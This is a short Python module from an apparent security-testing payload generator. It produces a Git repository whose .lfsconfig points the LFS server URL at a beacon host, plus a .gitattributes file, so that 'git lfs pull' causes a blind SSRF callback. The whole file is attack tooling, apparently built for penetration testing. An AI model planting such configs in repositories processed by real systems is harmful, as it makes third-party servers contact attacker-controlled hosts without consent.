"""Git LFS payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class GitLfs(MultiFileGenerator):
    category = "git"
    name = "lfs"
    description = "Blind SSRF via custom LFS server URL"
    tags = ["blind-ssrf", "git", "lfs"]
    output_file = ".lfsconfig"

    def generate(self):
        lfsconfig = f"""[lfs]
    url = {self.beacon_url}
"""

        gitattributes = """# Treat bin files as LFS
*.bin filter=lfs diff=lfs merge=lfs -text
"""

        return [
            GeneratedFile(path=".lfsconfig", content=lfsconfig),
            GeneratedFile(path=".gitattributes", content=gitattributes),
        ]

    def trigger_command(self) -> str:
        return "git lfs pull"
